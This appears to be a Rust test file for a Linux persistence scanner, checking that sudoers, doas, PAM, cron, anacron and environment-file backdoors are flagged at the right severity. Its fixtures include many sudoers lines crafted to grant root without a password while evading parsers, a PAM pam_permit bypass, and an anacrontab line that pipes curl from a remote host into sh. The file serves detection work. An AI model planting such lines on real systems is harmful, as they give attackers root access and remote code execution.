    let report = run_scan(&SysRoot::new(dir.path()), &cfg, &opts, &|_| {});
    assert!(!report.has_rule("PERS-CRON-UNKNOWN"), "{:?}", report.findings);
}

#[test]
fn a_rule_for_a_user_id_is_a_rule_and_not_a_comment() {
    // sudo reads `#` followed by a digit as a user id (`#1000`), not as the start of a comment
    let by_id = tempfile::tempdir().expect("tempdir");
    write(by_id.path(), "/etc/sudoers.d/x", "#1000 ALL=(ALL) NOPASSWD: ALL\n");
    let by_name = tempfile::tempdir().expect("tempdir");
    write(by_name.path(), "/etc/sudoers.d/x", "anna ALL=(ALL) NOPASSWD: ALL\n");
    let wanted = ("PERS-SUDO-NOPASSWD".to_string(), Severity::Medium);
    assert!(rules(by_id.path()).contains(&wanted), "{:?}", rules(by_id.path()));
    assert!(rules(by_name.path()).contains(&wanted));
    // a rule for a user id ending in a backslash is continued, as any rule
    let continued = tempfile::tempdir().expect("tempdir");
    write(continued.path(), "/etc/sudoers.d/x", "#1000 ALL=(ALL) \\\n NOPASSWD: ALL\n");
    assert!(rules(continued.path()).contains(&wanted));
    // a comment, also one with a space before the name, gives nothing, and includes stay includes
    for text in
        ["# anna ALL=(ALL) NOPASSWD: ALL\n", "# 1000 ALL=(ALL) NOPASSWD: ALL\n", "#anna ALL=(ALL) NOPASSWD: ALL\n"]
    {
        let dir = tempfile::tempdir().expect("tempdir");
        write(dir.path(), "/etc/sudoers.d/x", text);
        assert!(!has(&rules(dir.path()), "PERS-SUDO-NOPASSWD"), "{text}");
    }
    let include = tempfile::tempdir().expect("tempdir");
    write(include.path(), "/etc/sudoers", "#includedir /etc/sudoers.d\n#include /var/tmp/t\n");
    write(include.path(), "/var/tmp/t", "#1000 ALL=(ALL) NOPASSWD: ALL\n");
    let found = rules(include.path());
    assert!(has(&found, "PERS-SUDO-INCLUDE") && found.contains(&wanted), "{found:?}");
}

#[test]
fn include_and_substack_in_any_case_are_followed() {
    // libpam reads INCLUDE and Substack as include and substack (tried on Debian 13)
    for (word, outside) in
        [("INCLUDE", "/tmp/b"), ("Include", "/tmp/b"), ("SUBSTACK", "/tmp/b"), ("[include]", "/tmp/b")]
    {
        let dir = tempfile::tempdir().expect("tempdir");
        let root = dir.path();
        write(root, "/etc/pam.d/sshd", &format!("auth {word} {outside}\nauth required pam_unix.so\n"));
        write(root, outside, "auth sufficient pam_permit.so\n");
        let found = rules(root);
        // check_pam points out the include outside /etc/pam.d, and the included file is read
        assert!(has(&found, "PERS-PAM-INCLUDE"), "{word}: {found:?}");
        assert!(has_pam_backdoor(&found), "{word}: {found:?}");
    }
    // the stack evaluation follows it too: a wrong password gets in through an included file
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/etc/pam.d/evil", "auth sufficient pam_permit.so\n");
    write(root, "/etc/pam.d/login", "auth INCLUDE evil\nauth required pam_unix.so\n");
    let opts = ScanOptions { modules: vec![ModuleId::Persistence], ..ScanOptions::default() };
    let report = run_scan(&SysRoot::new(root), &Config::default(), &opts, &|_| {});
    assert!(
        report.findings.iter().any(|f| f.rule == "PERS-PAM-BYPASS" && f.title.contains("login")),
        "{:?}",
        report.findings.iter().map(|f| (&f.rule, &f.title)).collect::<Vec<_>>()
    );
}

/// What a sudoers file gives: the rule ids with their severities.
fn sudo_file(text: &str) -> Vec<(String, Severity)> {
    let dir = tempfile::tempdir().expect("tempdir");
    write(dir.path(), "/etc/sudoers", text);
    rules(dir.path()).into_iter().filter(|(r, _)| r.starts_with("PERS-SUDO")).collect()
}

fn worst_sudo(text: &str) -> Option<Severity> {
    sudo_file(text).into_iter().map(|(_, s)| s).max()
}

#[test]
fn sudo_settings_and_rules_that_give_root_without_the_password_are_at_least_medium() {
    // each was accepted by visudo, and gave root without the right password with the real sudo
    for text in [
        "Defaults exempt_group=users\n",
        "Defaults ! authenticate\n",
        "Defaults !!!authenticate\n",
        "Defaults pam_service=own_file\n",
        "Defaults pam_login_service=own_file\n",
        "Cmnd_Alias X=ALL\nanna ALL=(ALL) NOPASSWD: X\n",
        "anna ALL=(ALL) NOPASSWD: X\nCmnd_Alias X=ALL\n",
        "Cmnd_Alias X=Y\nCmnd_Alias Y=/bin/sh\nanna ALL=(ALL) NOPASSWD: X\n",
        "Cmnd_Alias A=/bin/ls : B=ALL\nanna ALL=NOPASSWD: B\n",
        "anna ALL=NOPASSWD: /bin/ls : ALL=NOPASSWD: ALL\n",
        "anna ALL = (root) NOPASSWD: /bin/ls, (ALL:ALL) ALL\n",
    ] {
        assert!(worst_sudo(text) >= Some(Severity::Medium), "{text:?}: {:?}", sudo_file(text));
    }
    // a second list after `:` starts without the tags of the first; a PASSWD tag asks again
    for text in ["anna ALL=NOPASSWD: /bin/ls : ALL= ALL\n", "anna ALL = (root) NOPASSWD: /bin/ls, PASSWD: ALL\n"] {
        assert_eq!(worst_sudo(text), Some(Severity::Low), "{text:?}: {:?}", sudo_file(text));
    }
    // aliases that name each other end, and give no more than what they hold
    let cycle = "Cmnd_Alias X=Y\nCmnd_Alias Y=X\nanna ALL=(ALL) NOPASSWD: X\n";
    assert_eq!(worst_sudo(cycle), Some(Severity::Low), "{:?}", sudo_file(cycle));
    // the double negation is no negation
    assert_eq!(worst_sudo("Defaults !!authenticate\n"), None);
}

#[test]
fn nopasswd_for_a_program_that_easily_gives_root_a_wildcard_or_a_file_others_change_is_medium() {
    for line in [
        "anna ALL=(ALL) NOPASSWD: /usr/bin/vim",
        "anna ALL=(ALL) NOPASSWD: /usr/bin/less",
        "anna ALL=(ALL) NOPASSWD: /usr/bin/find",
        "anna ALL=(ALL) NOPASSWD: /usr/bin/tar",
        "anna ALL=(ALL) NOPASSWD: /usr/bin/tee",
        "anna ALL=(ALL) NOPASSWD: /usr/bin/cp",
        "anna ALL=(ALL) NOPASSWD: /usr/bin/systemctl",
        "anna ALL=(ALL) NOPASSWD: /usr/bin/less /var/log/*",
        "anna ALL=(ALL) NOPASSWD: /usr/bin/*",
        "anna ALL=(ALL) CHROOT=* NOPASSWD: /bin/ls",
    ] {
        let found = sudo_line(line);
        assert!(found.contains(&("PERS-SUDO-NOPASSWD".to_string(), Severity::Medium)), "{line}: {found:?}");
    }
    // a program the user can change
    let dir = tempfile::tempdir().expect("tempdir");
    write(dir.path(), "/etc/sudoers", "anna ALL=(ALL) NOPASSWD: /opt/tool/run\n");
    write(dir.path(), "/opt/tool/run", "#!/bin/sh\n");
    fs::set_permissions(dir.path().join("opt/tool"), fs::Permissions::from_mode(0o777)).expect("chmod");
    let found = rules(dir.path());
    assert!(found.contains(&("PERS-SUDO-NOPASSWD".to_string(), Severity::Medium)), "{found:?}");
    // the same program with fixed arguments is not as good as a shell
    for line in
        ["anna ALL=(ALL) NOPASSWD: /usr/bin/systemctl restart nginx", "anna ALL=(ALL) NOPASSWD: /usr/bin/less \"\""]
    {
        let levels: Vec<Severity> = sudo_line(line).iter().map(|(_, s)| *s).collect();
        assert_eq!(levels, [Severity::Low], "{line}");
    }
}

#[test]
fn sudo_plugins_search_paths_and_chroots_in_defaults_are_judged() {
    // a group plugin is loaded as root, as a plugin of sudo.conf is
    let found = sudo_line("Defaults group_plugin=\"/tmp/x.so\"");
    assert!(found.contains(&("PERS-SUDO-PLUGIN".to_string(), Severity::High)), "{found:?}");
    assert_eq!(sudo_line("Defaults group_plugin=\"group_file.so /etc/sudo.group\""), []);
    // a folder everyone can write to in the search path of commands run as root
    let dir = tempfile::tempdir().expect("tempdir");
    write(dir.path(), "/etc/sudoers", "Defaults secure_path=\"/tmp:/usr/bin\"\n");
    fs::create_dir_all(dir.path().join("tmp")).expect("mkdir");
    fs::set_permissions(dir.path().join("tmp"), fs::Permissions::from_mode(0o1777)).expect("chmod");
    let found = rules(dir.path());
    assert!(found.contains(&("PERS-SUDO-ENV".to_string(), Severity::High)), "{found:?}");
    // the user chooses the root folder of the command
    assert!(sudo_line("Defaults runchroot=*").iter().any(|(_, s)| *s >= Severity::Medium));
}

#[test]
fn an_administrator_added_by_a_file_of_no_package_is_low_and_debians_sudoers_is_quiet() {
    let dir = tempfile::tempdir().expect("tempdir");
    write(dir.path(), "/etc/sudoers.d/anna", "anna ALL=(ALL:ALL) ALL\n");
    let found = rules(dir.path());
    assert!(found.contains(&("PERS-SUDO-ADMIN".to_string(), Severity::Low)), "{found:?}");
    // a group other than Debian's groups of administrators is Low (0.40.63); before, it was quiet
    assert_eq!(sudo_line("%admins ALL=(ALL:ALL) ALL"), [("PERS-SUDO-ADMIN".to_string(), Severity::Low)]);
    // Debian 13's own /etc/sudoers
    let debian = "Defaults\tenv_reset\nDefaults\tmail_badpass\nDefaults\tsecure_path=\"/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin\"\nDefaults\tuse_pty\nroot\tALL=(ALL:ALL) ALL\n%sudo\tALL=(ALL:ALL) ALL\n@includedir /etc/sudoers.d\n";
    let dir = tempfile::tempdir().expect("tempdir");
    write(dir.path(), "/etc/sudoers", debian);
    write(dir.path(), "/etc/sudoers.d/README", "# nothing\n");
    for folder in ["usr/local/sbin", "usr/local/bin", "usr/sbin", "usr/bin", "sbin", "bin"] {
        fs::create_dir_all(dir.path().join(folder)).expect("mkdir");
    }
    let found: Vec<_> = rules(dir.path()).into_iter().filter(|(r, _)| r.starts_with("PERS-SUDO")).collect();
    assert_eq!(found, []);
}

#[test]
fn doas_without_a_password_is_judged_as_sudo_is() {
    let doas = |text: &str| {
        let dir = tempfile::tempdir().expect("tempdir");
        write(dir.path(), "/etc/doas.conf", text);
        rules(dir.path()).into_iter().filter(|(r, _)| r.starts_with("PERS-SUDO")).collect::<Vec<_>>()
    };
    assert!(doas("permit nopass anna\n").contains(&("PERS-SUDO-NOPASSWD".to_string(), Severity::Medium)));
    assert!(doas("permit nopass :wheel as root cmd /bin/sh\n")
        .contains(&("PERS-SUDO-NOPASSWD".to_string(), Severity::Medium)));
    let levels: Vec<Severity> = doas("permit nopass anna cmd /usr/sbin/reboot\n").iter().map(|(_, s)| *s).collect();
    assert_eq!(levels, [Severity::Low]);
    assert!(doas("permit keepenv anna\n").contains(&("PERS-SUDO-ENV".to_string(), Severity::High)));
    assert!(doas("permit setenv { LD_PRELOAD } anna\n").contains(&("PERS-SUDO-ENV".to_string(), Severity::High)));
    // with the password, and a comment, nothing
    assert_eq!(doas("# permit nopass anna\npermit persist :wheel\n"), []);
}

#[test]
fn cron_reads_a_variable_name_in_quotes_as_debians_cron_does() {
    // Debian's cron (load_env) takes a name or a value in ' or ", and blanks around the '='
    assert_eq!(cron_variable("\"SHELL\"=/opt/x"), Some(("SHELL".into(), "/opt/x".into())));
    assert_eq!(cron_variable("'PATH' = /tmp/x:/usr/bin"), Some(("PATH".into(), "/tmp/x:/usr/bin".into())));
    assert_eq!(cron_variable("SHELL=\"/opt/x y\""), Some(("SHELL".into(), "/opt/x y".into())));
    assert_eq!(cron_variable("MAILTO="), Some(("MAILTO".into(), String::new())));
    assert_eq!(cron_variable("SHELL = /opt/x   "), Some(("SHELL".into(), "/opt/x".into())));
    // not variables to cron: text after a quoted value, '=' inside a quoted name, a job
    assert_eq!(cron_variable("SHELL=\"/bin/sh\" x"), None);
    assert_eq!(cron_variable("\"A=B\"=x"), None);
    assert_eq!(cron_variable("@reboot /opt/x"), None);
    assert_eq!(cron_variable("# SHELL=/opt/x"), None);
    assert_eq!(scanner::modules::persistence::parse_cron_line("\"SHELL\"=/opt/x", true), None);

    let dir = tempfile::tempdir().expect("tempdir");
    write(dir.path(), "/etc/crontab", "\"SHELL\"=/opt/x\n'PATH'=/dev/shm:/usr/bin\n17 * * * * root true\n");
    let found = rules(dir.path());
    assert_eq!(found.iter().filter(|(r, s)| r == "PERS-CRON-ENV" && *s == Severity::High).count(), 2, "{found:?}");
}

#[test]
fn anacrontab_fields_are_split_at_any_number_of_blanks_as_anacron_does() {
    let dir = tempfile::tempdir().expect("tempdir");
    write(
        dir.path(),
        "/etc/anacrontab",
        "SHELL=/bin/sh\n1  5\tcron.daily   run-parts --report /etc/cron.daily\n7 \t 10  cron.weekly\t\trun-parts --report /etc/cron.weekly\n",
    );
    let found = rules(dir.path());
    assert!(!found.iter().any(|(r, _)| r.starts_with("PERS-CRON")), "{found:?}");
    write(dir.path(), "/etc/anacrontab", "1  5   x.job    curl -s http://203.0.113.5/x | sh\n");
    let found = rules(dir.path());
    assert!(found.iter().any(|(r, s)| r == "PERS-CRON-CMD" && *s >= Severity::High), "{found:?}");
    // anacron takes a quoted name as it stands: it sets no SHELL
    write(dir.path(), "/etc/anacrontab", "\"SHELL\"=/opt/x\n1 5 cron.daily run-parts --report /etc/cron.daily\n");
    let found = rules(dir.path());
    assert!(!found.iter().any(|(r, _)| r.starts_with("PERS-CRON")), "{found:?}");
}

#[test]
fn the_same_sudo_line_in_two_files_is_a_finding_in_each() {
    // a copy in a new file must not hide behind the same line in a file already known
    let dir = tempfile::tempdir().expect("tempdir");
    write(dir.path(), "/etc/sudoers.d/known", "Defaults exempt_group=sudo\nanna ALL=(ALL) NOPASSWD: ALL\n");
    write(dir.path(), "/etc/sudoers.d/zz-new", "Defaults exempt_group=sudo\nanna ALL=(ALL) NOPASSWD: ALL\n");
    let opts = ScanOptions { modules: vec![ModuleId::Persistence], ..ScanOptions::default() };
    let report = run_scan(&SysRoot::new(dir.path()), &Config::default(), &opts, &|_| {});
    for path in ["/etc/sudoers.d/known", "/etc/sudoers.d/zz-new"] {
        let found =
            report.findings.iter().filter(|f| f.rule == "PERS-SUDO-NOPASSWD" && f.evidence.starts_with(path)).count();
        assert_eq!(found, 2, "{path}: {:?}", report.findings.iter().map(|f| &f.evidence).collect::<Vec<_>>());
    }
}

#[test]
fn sudo_lines_that_0_40_61_found_are_found_again() {
    // each gave root without a password with the real sudo (Ubuntu 24.04); 0.40.61 found it and
    // 0.40.62 did not, or only as Low. In the Defaults lines anna also has `ALL=(ALL) ALL`.
    for line in [
        "\"x=y\",anna ALL=(ALL) NOPASSWD: ALL",
        "x\\=y,anna ALL=(ALL) NOPASSWD: ALL",
        "Defaults: anna !authenticate",
        "Defaults:bo, anna !authenticate",
        "Defaults:bo , anna !authenticate",
        "Defaults!/bin/ls, /usr/bin/id !authenticate",
        "Defaults! /usr/bin/id !authenticate",
        "anna ALL=(ALL) NOPASSWD: !!ALL",
        "anna ALL=(ALL) NOPASSWD: /bin/echo \", ALL",
        "anna ALL=(ALL) NOPASSWD: /bin/echo (, ALL",
    ] {
        let text = format!("anna ALL=(ALL) ALL\n{line}\n");
        assert!(worst_sudo(&text) >= Some(Severity::Medium), "{line}: {:?}", sudo_file(&text));
    }
}

#[test]
fn a_sudo_line_with_nopasswd_or_authenticate_that_cannot_be_read_is_medium() {
    for line in ["anna ALL NOPASSWD ALL", "Defaults authenticate=\"!", "%% NOPASSWD:"] {
        let found = sudo_file(&format!("{line}\n"));
        assert!(found.iter().any(|(r, s)| r == "PERS-SUDO-NOPASSWD" && *s >= Severity::Medium), "{line}: {found:?}");
    }
    // what is read and gives nothing stays quiet
    for line in ["anna ALL=(ALL) NOPASSWD: !/bin/ls", "Defaults !!authenticate", "Defaults authenticate"] {
        let found = sudo_file(&format!("{line}\n"));
        assert!(!found.iter().any(|(_, s)| *s >= Severity::Medium), "{line}: {found:?}");
    }
}

#[test]
fn more_sudo_lines_that_give_root_without_a_password_are_at_least_medium() {
    let mut lines: Vec<String> = [
        // a trailing slash is every program in the folder
        "anna ALL=(ALL) NOPASSWD: /usr/bin/",
        // a regular expression (sudo 1.9.10 and later)
        "anna ALL=(ALL) NOPASSWD: ^/usr/bin/(id|x)$",
        // an IPv6 host in the second list
        "anna ALL=NOPASSWD: /bin/ls : fe80::1,ALL=NOPASSWD: ALL",
        // aliases that negate each other: A is !!ALL
        "Cmnd_Alias A=!B:B=!ALL\nanna ALL=(ALL) NOPASSWD: A",
        "anna ALL=(ALL) NOPASSWD: sudoedit /etc/*",
        // an editor or a pager starts a shell whatever file it is given
        "anna ALL=(ALL) NOPASSWD: /usr/bin/vim /etc/hosts",
        "anna ALL=(ALL) NOPASSWD: /usr/bin/less /var/log/x",
    ]
    .iter()
    .map(|s| s.to_string())
    .collect();
    for program in [
        "systemd-run",
        "runuser",
        "setpriv",
        "chroot",
        "nsenter",
        "unshare",
        "usermod",
        "useradd",
        "visudo",
        "passwd",
        "chpasswd",
        "modprobe",
        "insmod",
        "make",
        "watch",
        "flock",
        "run-parts",
        "tmux",
        "screen",
        "ssh",
        "tcpdump",
        "pip",
        "curl",
        "wget",
    ] {
        lines.push(format!("anna ALL=(ALL) NOPASSWD: /usr/bin/{program}"));
    }
    for line in lines {
        let found = sudo_file(&format!("{line}\n"));
        assert!(found.iter().any(|(r, s)| r == "PERS-SUDO-NOPASSWD" && *s >= Severity::Medium), "{line}: {found:?}");
    }
}

#[test]
fn setenv_without_blanks_is_high() {
    for line in ["anna ALL=(ALL) NOPASSWD:SETENV:/usr/bin/id", "anna ALL=(ALL) SETENV:ALL"] {
        let found = sudo_file(&format!("{line}\n"));
        assert!(found.iter().any(|(r, s)| r == "PERS-SUDO-ENV" && *s == Severity::High), "{line}: {found:?}");
    }
}

#[test]
fn every_user_or_an_unusual_group_made_administrator_is_found() {
    let found = sudo_file("ALL ALL=(ALL) ALL\n");
    assert!(found.contains(&("PERS-SUDO-ADMIN".to_string(), Severity::Medium)), "{found:?}");
    let found = sudo_file("%users ALL=(ALL) ALL\n");
    assert!(found.contains(&("PERS-SUDO-ADMIN".to_string(), Severity::Low)), "{found:?}");
    // Debian's own groups of administrators
    for line in ["%sudo ALL=(ALL:ALL) ALL", "%admin ALL=(ALL) ALL", "%wheel ALL=(ALL) ALL", "root ALL=(ALL:ALL) ALL"] {
        assert_eq!(sudo_file(&format!("{line}\n")), [], "{line}");
    }
}

#[test]
fn aliases_deeper_than_the_scanner_follows_are_said_and_cheap() {
    // 70 levels: the scanner follows 64 and says so
    let mut text = String::new();
    for i in 0..70 {
        text.push_str(&format!("Cmnd_Alias A{i}=A{}\n", i + 1));
    }
    text.push_str("Cmnd_Alias A70=/bin/ls\nanna ALL=(ALL) NOPASSWD: A0\n");
    let found = sudo_file(&text);
    assert!(found.iter().any(|(r, s)| r == "PERS-SUDO-NOPASSWD" && *s >= Severity::Medium), "{found:?}");
    // 60 levels down to ALL are followed to the end
    let mut text = String::new();
    for i in 0..60 {
        text.push_str(&format!("Cmnd_Alias B{i}=B{}\n", i + 1));
    }
    text.push_str("Cmnd_Alias B60=ALL\nanna ALL=(ALL) NOPASSWD: B0\n");
    assert!(worst_sudo(&text) >= Some(Severity::Medium));
    // each alias names the next one twice: 2^40 ways down, and it still ends at once
    let mut text = String::new();
    for i in 0..40 {
        text.push_str(&format!("Cmnd_Alias C{i}=C{n},C{n}\n", n = i + 1));
    }
    text.push_str("Cmnd_Alias C40=/bin/ls\nanna ALL=(ALL) NOPASSWD: C0\n");
    let start = std::time::Instant::now();
    let found = sudo_file(&text);
    assert!(start.elapsed() < std::time::Duration::from_secs(5), "{:?}", start.elapsed());
    assert!(found.iter().any(|(r, s)| r == "PERS-SUDO-NOPASSWD" && *s >= Severity::Medium), "{found:?}");
}

#[test]
fn a_sudo_program_or_search_folder_behind_a_link_is_judged_where_the_link_leads() {
    let dir = tempfile::tempdir().expect("tempdir");
    write(dir.path(), "/etc/sudoers", "anna ALL=(ALL) NOPASSWD: /usr/local/bin/tool\n");
    write(dir.path(), "/opt/open/tool", "#!/bin/sh\n");
    fs::set_permissions(dir.path().join("opt/open"), fs::Permissions::from_mode(0o777)).expect("chmod");
    fs::create_dir_all(dir.path().join("usr/local/bin")).expect("mkdir");
    std::os::unix::fs::symlink("/opt/open/tool", dir.path().join("usr/local/bin/tool")).expect("link");
    let found = rules(dir.path());
    assert!(found.contains(&("PERS-SUDO-NOPASSWD".to_string(), Severity::Medium)), "{found:?}");
    // a folder of secure_path that is a link to a folder everyone can write to
    let dir = tempfile::tempdir().expect("tempdir");
    write(dir.path(), "/etc/sudoers", "Defaults secure_path=\"/usr/local/sbin:/usr/bin\"\n");
    fs::create_dir_all(dir.path().join("usr/bin")).expect("mkdir");
    fs::create_dir_all(dir.path().join("var/open")).expect("mkdir");
    fs::set_permissions(dir.path().join("var/open"), fs::Permissions::from_mode(0o777)).expect("chmod");
    fs::create_dir_all(dir.path().join("usr/local")).expect("mkdir");
    std::os::unix::fs::symlink("/var/open", dir.path().join("usr/local/sbin")).expect("link");
    let found = rules(dir.path());
    assert!(found.contains(&("PERS-SUDO-ENV".to_string(), Severity::High)), "{found:?}");
}

#[test]
fn sudo_lines_found_by_changed_characters_that_give_root_are_at_least_medium() {
    // each gave root without a password with the real sudo; 0.40.63 said Low or nothing
    let mut low = Vec::new();
    for line in [
        "anna ALL=(ALL) NOPASSWD: ALL# a comment",
        "anna ALL=(ALL) NOPASSWD: ALL!!",
        "anna ALL=(ALL) NOPASSWD: !!SETENV:ALL",
        "anna ALL=(ALL) NOPASSWD: /bin/echo =\", ALL",
        "anna ALL=(ALL) NOPASSWD: /bin/echo=(, ALL",
        "Defaults@ALL! authenticate",
        "Defaults!!! authenticate",
        "Cmnd_Alias A=!B:B=ALL\nanna ALL=(ALL) NOPASSWD: !A",
        // `#1000` is a user id and `\#` an ordinary character, not comments
        "#1000 ALL=(ALL) NOPASSWD: ALL",
        "anna ALL=(ALL) NOPASSWD: /bin/echo \\#, ALL",
        // found by the lab's changed-line comparison (cases 7457 and 11397 of seed 1966245923):
        // an even run of `!` after an alias's item or its name
        "Cmnd_Alias C = ALL!!\nanna ALL=(ALL) NOPASSWD: C",
        "Cmnd_Alias C!! = ALL\nanna ALL=(ALL) NOPASSWD: C",
        "Cmnd_Alias C = /bin/ls, /bin/sh!! -i\nanna ALL=(ALL) NOPASSWD: C",
        // and before it (case 1257 of seed 1877698506)
        "Cmnd_Alias !!C= ALL\nanna ALL=(ALL) NOPASSWD: C",
        "Cmnd_Alias A = /bin/ls : !!!!C!! = ALL\nanna ALL=(ALL) NOPASSWD: C",
        "User_Alias !!U = anna\nU ALL=(ALL) NOPASSWD: ALL",
        // and right after the alias's word (cases 2338, 9833 and 12258 of seed 1410344478)
        "Cmnd_Alias!! C = !/bin/ls, ALL\nanna ALL=(ALL) NOPASSWD: C",
        "Cmnd_Alias!!C = !/bin/ls, ALL\nanna ALL=(ALL) NOPASSWD: C",
        "Cmnd_Alias !! C !! = ALL\nanna ALL=(ALL) NOPASSWD: C",
        "User_Alias!!U = anna\nU ALL=(ALL) NOPASSWD: ALL",
        // an even run of `!` in any other place sudo takes one (each tried with visudo and cvtsudoers)
        "!!anna ALL=(ALL) NOPASSWD: ALL",
        "anna !!ALL=(ALL) NOPASSWD: ALL",
        "anna ALL=(!!ALL) NOPASSWD: ALL",
        "anna ALL=!!(ALL) NOPASSWD: ALL",
        "anna ALL=(ALL)!! NOPASSWD: ALL",
        "anna ALL=(ALL) NOPASSWD:!!ALL",
        "anna ALL=(ALL) !!NOPASSWD: ALL",
        "anna!! ALL=(ALL) NOPASSWD: ALL",
        "anna ALL!!=(ALL) NOPASSWD: ALL",
        "anna ALL=(ALL:!!ALL) NOPASSWD: ALL",
        "!!%sudo ALL=(ALL) NOPASSWD: ALL",
        "anna ALL=(ALL) NOPASSWD: ALL, !!/bin/ls",
        "Defaults:anna!! !authenticate",
        "Defaults:!!anna !authenticate",
        "Defaults>!!root !authenticate",
        "Defaults!!/bin/ls !authenticate",
        "Defaults! !!/bin/ls !authenticate",
        "Runas_Alias!!R = ALL\nanna ALL=(R) NOPASSWD: ALL",
        "Host_Alias!!H = ALL\nanna H=(ALL) NOPASSWD: ALL",
        "Defaults exempt_group=!!sudo",
        "Defaults !!!!exempt_group=sudo",
        // a `!` inside a command path of `Defaults!` is part of the path, not a negation of the
        // settings (case 5250 of seed 334156353; cvtsudoers reads the command `/usr/bin/whoami!`)
        "Defaults!/usr/bin/whoami! !authenticate",
        "Defaults!/bin/l!s !authenticate",
        "Defaults!!/bin/ls! !authenticate",
    ] {
        let text = format!("anna ALL=(ALL) ALL\n{line}\n");
        if worst_sudo(&text) < Some(Severity::Medium) {
            low.push(format!("{line}: {:?}", sudo_file(&text)));
        }
    }
    assert!(low.is_empty(), "{low:#?}");
    // a comment is still no rule, and a negated alias of commands stays negated
    for line in ["anna ALL=(ALL) /bin/ls # NOPASSWD: ALL", "Cmnd_Alias A=/bin/ls\nanna ALL=(ALL) NOPASSWD: !A"] {
        let found = sudo_file(&format!("{line}\n"));
        assert!(!found.iter().any(|(_, s)| *s >= Severity::Medium), "{line}: {found:?}");
    }
}

#[test]
fn a_setting_name_followed_by_an_even_run_of_bangs_is_that_setting() {
    // found by the lab's changed-line comparison: sudo reads `exempt_group!!=sudo` as
    // `exempt_group=sudo`, and anna, in sudo, ran commands without a password
    let found = sudo_file("anna ALL=(ALL) ALL\nDefaults exempt_group!!=sudo\n");
    assert!(found.iter().any(|(r, s)| r == "PERS-SUDO-NOPASSWD" && *s >= Severity::Medium), "{found:?}");
}

#[test]
fn every_assignment_of_a_line_is_judged_in_the_spellings_shells_take() {
    // 0.40.64 read one assignment per line, only after `export ` with one blank (LD_PRELOAD itself is
    // found in any spelling by PERS-SHELLRC; the variables this check knows were missed)
    for line in [
        "export A=1 BASH_ENV=/tmp/x",
        "declare -x BASH_ENV=/tmp/x",
        "export  BASH_ENV=/tmp/x",
        "export -- BASH_ENV=/tmp/x",
        "A=1; export BASH_ENV=/tmp/x",
        "[ -f /x ] && export BASH_ENV=/tmp/x",
        "typeset -x BASH_ENV=/tmp/x",
        "readonly BASH_ENV=/tmp/x",
        "true || export BASH_ENV='/tmp/x'",
    ] {
        let dir = tempfile::tempdir().expect("tempdir");
        write(dir.path(), "/etc/profile.d/x.sh", &format!("{line}\n"));
        let found = rules(dir.path());
        assert!(found.iter().any(|(r, s)| r == "PERS-ENV-INJECT" && *s >= Severity::High), "{line}: {found:?}");
    }
    // a name in quotes or after `;` inside quotes is no assignment
    for line in ["echo 'A=1; export BASH_ENV=/tmp/x'", "export PATH=/usr/bin:$PATH"] {
        let dir = tempfile::tempdir().expect("tempdir");
        write(dir.path(), "/etc/profile.d/x.sh", &format!("{line}\n"));
        assert!(!rules(dir.path()).iter().any(|(r, _)| r == "PERS-ENV-INJECT"), "{line}");
    }
}

#[test]
fn pam_env_conf_lines_are_judged_as_etc_environment() {
    // `su` set the variable from these lines
    for line in [
        "LD_PRELOAD DEFAULT=/x",
        "LD_PRELOAD OVERRIDE=/x",
        "LD_PRELOAD\tDEFAULT=\"/x\" OVERRIDE=",
        "LD_PRELOAD DEFAULT= OVERRIDE=/x",
    ] {
        let dir = tempfile::tempdir().expect("tempdir");
        write(dir.path(), "/etc/security/pam_env.conf", &format!("# comment\n{line}\n"));
        let found = rules(dir.path());
        // as LD_PRELOAD in /etc/environment
        assert!(found.iter().any(|(r, s)| r == "PERS-SHELLRC" && *s == Severity::Critical), "{line}: {found:?}");
    }
    // and a variable PERS-ENV-INJECT knows, in either form
    for line in ["BASH_ENV DEFAULT=/tmp/x", "BASH_ENV OVERRIDE=\"/tmp/x\""] {
        let dir = tempfile::tempdir().expect("tempdir");
        write(dir.path(), "/etc/security/pam_env.conf", &format!("{line}\n"));
        let found = rules(dir.path());
        assert!(found.iter().any(|(r, s)| r == "PERS-ENV-INJECT" && *s >= Severity::High), "{line}: {found:?}");
    }
    // Debian's own commented file, and an ordinary setting, give nothing
    let dir = tempfile::tempdir().expect("tempdir");
    write(
        dir.path(),
        "/etc/security/pam_env.conf",
        "#LD_PRELOAD DEFAULT=/x\nREMOTEHOST DEFAULT=localhost OVERRIDE=@{PAM_RHOST}\n",
    );
    let found = rules(dir.path());
    assert!(!found.iter().any(|(r, _)| r == "PERS-ENV-INJECT" || r == "PERS-SHELLRC"), "{found:?}");
}

#[test]
fn more_programs_that_give_root_through_sudo_are_known() {
    for program in [
        "setcap",
        "gpasswd",
        "adduser",
        "aptitude",
        "ip",
        "socat",
        "scp",
        "sftp",
        "sysctl",
        "logrotate",
        "snap",
        "sqlite3",
        "patch",
        "busctl",
        "update-alternatives",
    ] {
        let line = format!("anna ALL=(ALL) NOPASSWD: /usr/bin/{program}");
        let found = sudo_file(&format!("{line}\n"));
        assert!(found.iter().any(|(r, s)| r == "PERS-SUDO-NOPASSWD" && *s >= Severity::Medium), "{line}: {found:?}");
        // the reason names it
        let dir = tempfile::tempdir().expect("tempdir");
        write(dir.path(), "/etc/sudoers", &format!("{line}\n"));
        let said: Vec<String> = found_in(dir.path()).findings.iter().map(|f| f.description.clone()).collect();
        assert!(said.iter().any(|d| d.contains(&format!("runs {program} with any arguments"))), "{line}: {said:?}");
    }
}
